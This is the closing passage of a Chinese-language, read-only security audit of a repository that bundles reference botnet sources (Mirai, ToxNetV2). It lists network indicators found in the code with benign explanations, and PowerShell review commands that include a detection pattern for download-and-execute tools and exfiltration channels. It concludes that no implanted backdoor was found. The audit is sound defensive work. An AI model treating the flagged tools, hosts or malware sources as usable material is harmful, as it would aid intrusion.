| `185.14.30.213` | `third_party/toxcore-0.2.25-windows-x86_64/bin/save-generator.exe` | 上游 toxcore 工具的 DHT bootstrap 节点 |
| `https://youtu.be/dQw4w9WgXcQ` | `mirai/mirai/bot/table.c`（XOR 解码） | 原版 Mirai 的 `TABLE_KILLER_SAFE` 彩蛋字符串，非网络外联 |
| `github.com/mcgx1/atomic-lab`、`hackforums.net`、`img.shields.io` | 根 `README*.md`、`FORUM-POST.md`、`PACKAGE-INFO.txt` | 项目主页/社区/徽章 |
| `pastebin.com`、`santasbigcandycane.cx`、`65.222.202.53` | `mirai/ForumPost.md/.txt`、`third_party/toxnetv2/README.md` | 历史恶意软件资料中的引用；非执行代码 |

## 附录 C：复核命令示例（只读）

```powershell
# 隐藏文件 / 重解析点
Get-ChildItem -LiteralPath 'Y:\源码\源码\atomic-lab-main' -Force -Recurse |
  Where-Object { $_.Name -like '.*' -or $_.Attributes -match 'ReparsePoint' }

# NTFS 备用数据流
Get-Item -LiteralPath <file> -Stream * | Where-Object {
  $_.Stream -notin ':$DATA','Zone.Identifier' }

# 高信号关键词扫描（示例）
Get-ChildItem -LiteralPath <scoped-dirs> -Recurse -File |
  Select-String -Pattern 'Invoke-Expression|FromBase64String|certutil|bitsadmin|mshta|schtasks|reg add|base64\s+-d|curl\s|wget\s|telegram|discord|webhook' -CaseSensitive:$false

# 上游基线比对（示例：逐文件 SHA-256）
$a = 'Y:\源码\源码\atomic-lab-main\third_party\toxnetv2'
$b = 'Y:\源码\源码\atomic-lab-main\botnet-sources\c2-frameworks\Sewer2K__ToxNetV2'
Get-ChildItem -LiteralPath $a -Recurse -File |
  Where-Object { $_.FullName -notmatch '\\(toxcore-0\.2\.22|toxcore_build_mips|libsodium-stable|cross_libs)\\' } |
  ForEach-Object {
    $rel = $_.FullName.Substring($a.Length + 1)
    [pscustomobject]@{
      File = $rel
      Same = (Get-FileHash -LiteralPath $_.FullName -Algorithm SHA256).Hash -eq
             (Get-FileHash -LiteralPath (Join-Path $b $rel) -Algorithm SHA256).Hash
    }
  } | Group-Object Same | Select-Object Count, Name
```

---

**审计结论重申**：本次只读审计未发现需要移除的隐藏后门/供应链植入物；需要优先处理的是解压不可信归档、第三方库镜像校验、`tox-transport.data` 密钥落盘、Mirai 实验室默认管理员口令，以及将上游 ToxNetV2/Mirai 参考恶意代码与发行物和 CI 构建路径隔离。
